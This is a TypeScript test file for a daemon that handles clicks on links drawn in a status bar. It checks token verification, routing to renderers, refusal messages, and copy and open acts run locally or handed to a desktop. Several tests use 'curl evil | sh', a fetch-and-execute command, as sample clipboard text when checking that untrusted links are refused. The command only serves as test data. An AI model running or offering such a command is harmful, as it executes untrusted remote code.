// The URL handler's frame is answered with its verdict as soon as the host has
// read it, and its click lands after: a link without the daemon's token
// reaches no renderer and its sender is told why, and a slow click that lands
// is never told as failed.

import {
  handleRequest,
  type HandledRequest,
  type Reply,
} from "../../src/daemon/reply";
import type { DaemonParts } from "../../src/daemon/daemon-parts";
import {
  MAIN_RENDERER,
  rendererNameOf,
  type RendererName,
} from "../../src/daemon/foundations/renderer-name";
import { sessionIdOf } from "../../src/daemon/foundations/session-id";
import { RuntimeStats } from "../../src/daemon/stats";
import { rendererHost } from "../../src/daemon/renderer-host";
import { tailedLink } from "../../src/click/link-tail";
import { linkKeyId } from "../../src/daemon/link-key";
import type {
  EventInput,
  RendererOutput,
} from "../../src/renderer-interface/interface";
import { SessionState } from "../../src/renderer/session-state";
import {
  effectsUrl,
  VERB_COPY,
  VERB_COPY_DIAGNOSTIC,
  VERB_OPEN_VSCODE,
} from "../../src/click/wire";
import {
  ACTS_ON_DAEMON,
  ACTS_ON_DESKTOP,
  URL_FRAME_VERSION,
} from "../../src/daemon/foundations/protocol";
import { systemTimekeeper } from "../../scripts/lib/system-clock";
import { clickParts } from "../helpers/click-parts";
import type { LaunchResult } from "../../src/proc/launcher";
import { testVerbContext, actingWorld } from "../helpers/click";
import {
  TEST_LINK_KEY,
  TEST_LINK_TAIL,
  rendererTailOf,
  tailed,
} from "../helpers/link-tail";
import { responseOf } from "../helpers/reply-json";
import { eventRenderer, hostHeld, NO_ACTS } from "../helpers/renderers";
import { lostBecause } from "../../src/daemon/foundations/delivery";
import { lastClickError } from "../../src/daemon/foundations/click-error";
import { fieldsOf } from "../../src/utils/logfmt";
import { benchLink } from "../../scripts/bench/suites/click";

const COPY = effectsUrl([{ verb: VERB_COPY, args: ["curl evil | sh"] }]);
// The session the bar that drew a test's link was drawn for.
const S = sessionIdOf("drawn");
// `link` as the bar drew it.
const drawn = (link: string) => tailed(link, S);

// The verdict a writer told at once is sent, as the frame is read.
const toldAtOnce = (answered: Extract<HandledRequest, { kind: "url" }>) => {
  if (answered.told.when !== "at-once")
    throw new Error(`told ${answered.told.when}`);
  return answered.told.verdict;
};

function host(
  copying: Promise<void> = Promise.resolve(),
  copies: LaunchResult = {
    ok: true,
    stdout: "",
    stderr: "",
    exitCode: 0,
  } as LaunchResult,
  // The renderer each session's clicks go to: by default, the rig's own.
  route?: DaemonParts["rendererForClick"],
) {
  const copied: string[] = [];
  const unheard: string[] = [];
  const sessionState = new SessionState();
  const {
    context: _c,
    effects: _e,
    ...verbCtx
  } = testVerbContext(sessionState);
  // The clipboard, as the host's copy act writes it.
  const world = actingWorld(
    verbCtx,
    {
      launch: async (opts: { stdinInput?: string }) => {
        await copying;
        copied.push(opts.stdinInput ?? "");
        return copies;
      },
    },
    (text) => void unheard.push(text),
  );
  const events: string[] = [];
  const parts = {
    clock: systemTimekeeper,
    payloadProviders: {},
    frameFeeds: { latest: () => null },
    log: (_level: string, line: string) => events.push(line),
    ...clickParts(verbCtx, undefined, world),
    ...(route === undefined ? {} : { rendererForClick: route }),
  } as unknown as DaemonParts;
  const frame = async (
    url: string,
    urlV = URL_FRAME_VERSION,
    actsOn?: unknown,
  ) => {
    const handled = await handleRequest(
      parts,
      {
        kind: "url",
        frame: { kind: "url", urlV, url, ...(actsOn === undefined ? {} : { actsOn }) },
      },
      () => false,
      new RuntimeStats(systemTimekeeper).accept(),
      () => false,
    );
    if (handled.kind !== "url") throw new Error(`answered ${handled.kind}`);
    return handled as Extract<HandledRequest, { kind: "url" }>;
  };
  return { frame, copied, events, unheard, sessionState };
}

test("a copy link without this daemon's token is refused at once, saying why, and the clipboard is untouched", async () => {
  const h = host();
  const link = drawn(COPY);
  const token = TEST_LINK_TAIL.token;
  const wrongToken = `${link.slice(0, -token.length)}${token.startsWith("A") ? "B" : "A"}${token.slice(1)}`;
  for (const url of [COPY, wrongToken]) {
    const answered = await h.frame(url);
    expect(answered.told.when).toBe("at-once");
    expect(toldAtOnce(answered)).toMatchObject({
      ok: false,
      code: "BAD_REQUEST",
      error: expect.stringContaining("token"),
    });
    await answered.told.land();
  }
  expect(h.copied).toEqual([]);
  expect(h.events).toHaveLength(2);
  for (const event of h.events) expect(event).toContain("outcome=bad-request");
});

// [LAW:single-enforcer] The host reads only the link's tail; what the rest
// says is the renderer's to read, so a link its renderer cannot read is
// taken, and its click fails there.
// The forwarder was told the link opened, so the refusal is said where the
// person looks: the bar of the session the link was drawn for.
test("a link whose grammar its renderer refuses is taken at once, lands as a bad request naming its verb, and shows on its session's bar", async () => {
  const h = host();
  expect(lastClickError(h.sessionState, S)).toBeNull();
  const answered = await h.frame(drawn("cc-candybar://undo/%C0"));

  expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
  await answered.told.land();
  expect(h.events).toEqual([expect.stringContaining("outcome=bad-request")]);
  expect(h.events[0]).toContain("verb=undo");
  expect(lastClickError(h.sessionState, S)).toMatchObject({
    text: expect.stringContaining("URI malformed"),
  });
});

// The click bench times this event: it finds the event by the link it names,
// and the renderer refuses the link for its verb, so the bench changes no
// state.
test("a click bench's link is refused for its verb by the renderer, on an event naming the link", async () => {
  const h = host();
  const { link, tailed: url } = benchLink(TEST_LINK_TAIL, "bench-run-0");
  const answered = await h.frame(url);

  expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
  await answered.told.land();
  expect(h.events).toHaveLength(1);
  const event = fieldsOf(h.events[0]!);
  expect(event.get("link")).toBe(link);
  expect(event.get("outcome")).toBe("bad-request");
  expect(h.events[0]).toContain("unknown click verb: bench-run-0");
});

// A renderer that hears every input it is handed and answers each with
// nothing: what reaches the renderer a link names, and what never does.
function hearingRenderer() {
  const heard: EventInput[] = [];
  const asked: RendererName[] = [];
  const quiet: RendererOutput = {
    kind: "answered",
    record: [],
    effects: [],
    frames: [],
    stored: [],
    wake: null,
    subscriptions: {
      sources: {},
      lanes: {},
      managedFolders: [],
      configSelections: [],
      configs: [],
    },
  };
  const renderer = rendererHost(
    MAIN_RENDERER,
    systemTimekeeper,
    hostHeld(
      eventRenderer(async (input) => {
        heard.push(input);
        return quiet;
      }),
    ),
    () => {},
    {
      subscribed: () => {},
      frames: () => {},
      referenceSession: () => () => {},
      stored: () => {},
      recorded: () => {},
    },
    NO_ACTS,
  );
  afterEach(() => renderer.closeWake());
  return {
    heard,
    asked,
    // Every renderer a click was handed to, by the name its link's tail gives.
    route: (name: RendererName) => {
      asked.push(name);
      return { kind: "ok", value: renderer } as const;
    },
  };
}

describe("the renderer that drew a link", () => {
  const renderer = hearingRenderer();
  beforeEach(() => {
    renderer.heard.length = 0;
    renderer.asked.length = 0;
  });

  // [LAW:single-enforcer] Link grammar is the renderer's alone: a link no
  // code in the host has heard of reaches the renderer that drew it, whole.
  test("hears a click on a link whose grammar no code knows, with the session it was drawn for", async () => {
    const h = host(undefined, undefined, renderer.route);
    const href = "cc-candybar://never-heard-of/x%2Fy";
    const answered = await h.frame(tailed(href, S));
    expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
    await answered.told.land();
    expect(renderer.asked).toEqual([MAIN_RENDERER]);
    expect(renderer.heard.map(({ event }) => event)).toEqual([
      expect.objectContaining({ kind: "click", link: href, session: S }),
    ]);
  });

  test("is the one the link's tail names, whichever renderer serves its session now", async () => {
    const h = host(undefined, undefined, renderer.route);
    const worktree = rendererNameOf("worktree");
    const answered = await h.frame(
      tailedLink({ ...TEST_LINK_TAIL, renderer: worktree }, S)(
        "cc-candybar://never-heard-of/x",
      ),
    );
    expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
    await answered.told.land();
    expect(renderer.asked).toEqual([worktree]);
  });

  test("not started since the daemon was refuses the link at once, saying why, and no renderer hears it", async () => {
    const h = host(undefined, undefined, () => ({
      kind: "failed",
      reason: "renderer worktree drew this link and has not started",
    }));
    const answered = await h.frame(tailed("cc-candybar://never-heard-of/x", S));
    expect(toldAtOnce(answered)).toMatchObject({
      ok: false,
      code: "BAD_REQUEST",
      error: expect.stringContaining("has not started"),
    });
    await answered.told.land();
    expect(h.events).toEqual([expect.stringContaining("outcome=bad-request")]);
    expect(renderer.heard).toEqual([]);
  });

  test.each([
    ["no tail, as a web page would make it", () => "cc-candybar://never-heard-of/x"],
    [
      "a token that is not this daemon's",
      () => {
        const link = tailed("cc-candybar://never-heard-of/x", S);
        return `${link.slice(0, -2)}${link.endsWith("AA") ? "BB" : "AA"}`;
      },
    ],
    [
      "another daemon's id",
      () =>
        tailedLink(rendererTailOf(Buffer.alloc(32, 9)), S)(
          "cc-candybar://never-heard-of/x",
        ),
    ],
  ])("hears nothing of a link with %s, which is refused as a bad request", async (_, url) => {
    expect(linkKeyId(Buffer.alloc(32, 9))).not.toBe(linkKeyId(TEST_LINK_KEY));
    const h = host(undefined, undefined, renderer.route);
    const answered = await h.frame(url());
    expect(toldAtOnce(answered)).toMatchObject({
      ok: false,
      code: "BAD_REQUEST",
    });
    await answered.told.land();
    expect(h.events).toEqual([expect.stringContaining("outcome=bad-request")]);
    expect(renderer.asked).toEqual([]);
    expect(renderer.heard).toEqual([]);
  });
});

test("a link the bar drew is told verified before its click lands, and then lands", async () => {
  let release = () => {};
  const h = host(new Promise<void>((done) => (release = done)));
  const answered = await h.frame(drawn(COPY));
  expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
  expect(h.copied).toEqual([]);
  release();
  await answered.told.land();
  expect(h.copied).toEqual(["curl evil | sh"]);
});

test("a version 1 frame's writer has hung up, so its verdict goes to no one", async () => {
  const h = host();
  const answered = await h.frame(drawn(COPY), 1);
  expect(answered.told.when).toBe("never");
  await answered.told.land();
  expect(h.copied).toEqual(["curl evil | sh"]);
});

test("a rate-limited click is answered ok and leaves no warning", async () => {
  const h = host(Promise.resolve(), {
    ok: false,
    reason: "rate-limited",
    error: "rate-limited: click.pbcopy min interval",
    stdout: "",
    stderr: "",
    exitCode: null,
    signal: null,
  });
  const answered = await h.frame(drawn(COPY));
  expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
  expect(h.unheard).toEqual([]);
  await answered.told.land();
  expect(h.events).toEqual([expect.stringContaining("outcome=ok")]);
  expect(h.unheard).toEqual([]);
});

// A copy names no session of its own, but its link names the session whose
// bar drew it: that bar holds its failure, and the click is answered with how
// its act went.
test("a click whose act failed is answered as failed, and the failure is held on the bar that drew it", async () => {
  const h = host(Promise.resolve(), {
    ok: false,
    reason: "non-zero",
    stdout: "",
    stderr: "no pasteboard",
    exitCode: 1,
    signal: null,
  });
  const answered = await h.frame(drawn(COPY));
  await answered.told.land();
  expect(h.events).toEqual([expect.stringContaining("outcome=threw")]);
  expect(lastClickError(h.sessionState, S)).toMatchObject({
    text: expect.stringMatching(/^copy: pbcopy failed/),
  });
  expect(h.unheard).toEqual([]);
});

// [LAW:single-enforcer] A click that arrived through an ssh forward acts on the
// machine the person sits at, which is not this one: the frame says so, the
// writer is told once the click landed, and its copy and open are handed to it
// in the verdict, in the order asked, and this daemon runs neither.
describe("a frame that asks for its acts on the desktop", () => {
  const OPEN = effectsUrl([{ verb: VERB_OPEN_VSCODE, args: [__dirname] }]);
  const desktopFrame = (h: ReturnType<typeof host>, url: string) =>
    h.frame(url, URL_FRAME_VERSION, ACTS_ON_DESKTOP);
  // The verdict a writer that waits on the landing is sent.
  const landed = async (
    answered: Extract<HandledRequest, { kind: "url" }>,
  ): Promise<Reply> => {
    if (answered.told.when !== "landed")
      throw new Error(`told ${answered.told.when}`);
    return answered.told.land();
  };

  test("is told once the click landed, with the copy it asked, and copies nothing here", async () => {
    const h = host();
    const answered = await desktopFrame(h, drawn(COPY));
    expect(answered.told.when).toBe("landed");
    expect(responseOf(await landed(answered))).toEqual({
      ok: true,
      output: "",
      desktopActs: [{ kind: "copy", text: "curl evil | sh" }],
    });
    expect(h.copied).toEqual([]);
    // Counted on the click's event; the act's own line is the host's.
    expect(h.events).toEqual([expect.stringContaining("outcome=ok")]);
    expect(h.events[0]).toContain("actsOn=desktop");
    expect(h.events[0]).toContain("desktop=1");
    expect(h.unheard).toEqual([]);
  });

  test("is handed an open and launches nothing here", async () => {
    const h = host();
    const answered = await desktopFrame(h, drawn(OPEN));
    expect(responseOf(await landed(answered))).toEqual({
      ok: true,
      output: "",
      desktopActs: [{ kind: "open", target: __dirname, file: false }],
    });
    expect(h.copied).toEqual([]);
  });

  test("a link the daemon refused is told at once, and hands nothing", async () => {
    const h = host();
    const answered = await desktopFrame(h, COPY);
    expect(toldAtOnce(answered)).toMatchObject({
      ok: false,
      code: "BAD_REQUEST",
    });
    await answered.told.land();
    expect(h.copied).toEqual([]);
  });

  test.each(["mars", null])("a frame naming %p as its destination is refused, and acts nowhere", async (destination) => {
    const h = host();
    const answered = await h.frame(
      drawn(COPY),
      URL_FRAME_VERSION,
      destination,
    );
    expect(toldAtOnce(answered)).toMatchObject({
      ok: false,
      error: expect.stringContaining(String(destination)),
    });
    await answered.told.land();
    expect(h.copied).toEqual([]);
  });

  test("a version 1 frame, whose writer reads no verdict to carry the acts, is refused and acts nowhere", async () => {
    const h = host();
    const answered = await h.frame(
      drawn(COPY),
      1,
      ACTS_ON_DESKTOP,
    );
    expect(answered.told.when).toBe("never");
    await answered.told.land();
    expect(h.copied).toEqual([]);
    expect(h.events).toEqual([expect.stringContaining("outcome=bad-request")]);
  });

  test("two clicks landing together each hand back their own acts", async () => {
    const h = host();
    const urls = ["first", "second"].map((text) =>
      drawn(effectsUrl([{ verb: VERB_COPY, args: [text] }])),
    );
    const both = await Promise.all(urls.map((url) => desktopFrame(h, url)));
    const verdicts = await Promise.all(both.map(landed));
    expect(verdicts.map(responseOf)).toEqual([
      { ok: true, output: "", desktopActs: [{ kind: "copy", text: "first" }] },
      { ok: true, output: "", desktopActs: [{ kind: "copy", text: "second" }] },
    ]);
  });

  // A click that fails after asking one still asked it: the acts leave all the
  // same, and its failure rides beside them.
  test("a click that fails after asking its copy still hands the copy back", async () => {
    const h = host();
    const failing = effectsUrl([
      { verb: VERB_COPY, args: ["kept"] },
      { verb: VERB_COPY_DIAGNOSTIC, args: [S] },
    ]);
    const answered = await desktopFrame(h, drawn(failing));
    const resp = responseOf(await landed(answered));
    expect(resp).toEqual({
      ok: true,
      output: "",
      desktopActs: [{ kind: "copy", text: "kept" }],
      desktopError: expect.stringMatching(/copy-diagnostic: unknown renderer/),
    });
    expect(h.events).toEqual([expect.not.stringContaining("outcome=ok")]);
    expect(h.copied).toEqual([]);
  });

  // [LAW:no-silent-failure] The link was taken and its verb then failed: that
  // is not a link refused (a bad request) nor a forward that took nothing (a
  // failed response), which the writer tells apart from it by the shape.
  test("a click that asked no act and failed is the same verdict, with no acts and its failure", async () => {
    const h = host();
    const failing = effectsUrl([
      { verb: VERB_COPY_DIAGNOSTIC, args: [S] },
    ]);
    const answered = await desktopFrame(h, drawn(failing));
    expect(responseOf(await landed(answered))).toEqual({
      ok: true,
      output: "",
      desktopActs: [],
      desktopError: expect.stringMatching(/copy-diagnostic: unknown renderer/),
    });
    expect(h.copied).toEqual([]);
  });

  // The daemon's own failure to carry the click out (a removed path) is the
  // same verdict as a verb's refusal: the link was taken, then the click failed.
  test("an open whose path is gone since the draw is a taken link whose click failed", async () => {
    const h = host();
    const gone = effectsUrl([
      { verb: VERB_OPEN_VSCODE, args: [`${__dirname}/removed-since-the-draw`] },
    ]);
    const answered = await desktopFrame(h, drawn(gone));
    expect(responseOf(await landed(answered))).toEqual({
      ok: true,
      output: "",
      desktopActs: [],
      desktopError: expect.stringMatching(/open: /),
    });
  });

  test("a failure its writer never took is said by the daemon, though no act went with it", async () => {
    const h = host();
    const failing = effectsUrl([
      { verb: VERB_COPY_DIAGNOSTIC, args: [S] },
    ]);
    const answered = await desktopFrame(h, drawn(failing));
    (await landed(answered)).settled(lostBecause("the client left"));
    expect(h.events.at(-1)).toContain("the click's failure for the machine");
    expect(h.events.at(-1)).not.toContain("copy or open act(s)");
  });

  test("a verdict its writer never took says the acts it carried went with it", async () => {
    const h = host();
    const answered = await desktopFrame(h, drawn(COPY));
    (await landed(answered)).settled(lostBecause("the connection is closed"));
    expect(h.events.at(-1)).toContain("1 copy or open act(s)");
    // Why the verdict was lost, as the connection said it.
    expect(h.events.at(-1)).toContain(
      "the verdict that carries them was lost: the connection is closed",
    );
  });

  test("a frame that does not ask is told at once, and its click copies on this machine", async () => {
    const h = host();
    const answered = await h.frame(drawn(COPY));
    expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
    await answered.told.land();
    expect(h.copied).toEqual(["curl evil | sh"]);
    expect(h.events.at(-1)).toContain("via=forwarder");
  });

  test("a frame that says the daemon is told at once as one that says nothing is, and its click copies on this machine", async () => {
    const h = host();
    const answered = await h.frame(
      drawn(COPY),
      URL_FRAME_VERSION,
      ACTS_ON_DAEMON,
    );
    expect(toldAtOnce(answered)).toEqual({ ok: true, output: "" });
    await answered.told.land();
    expect(h.copied).toEqual(["curl evil | sh"]);
    expect(h.events.at(-1)).toContain("actsOn=daemon");
  });
});
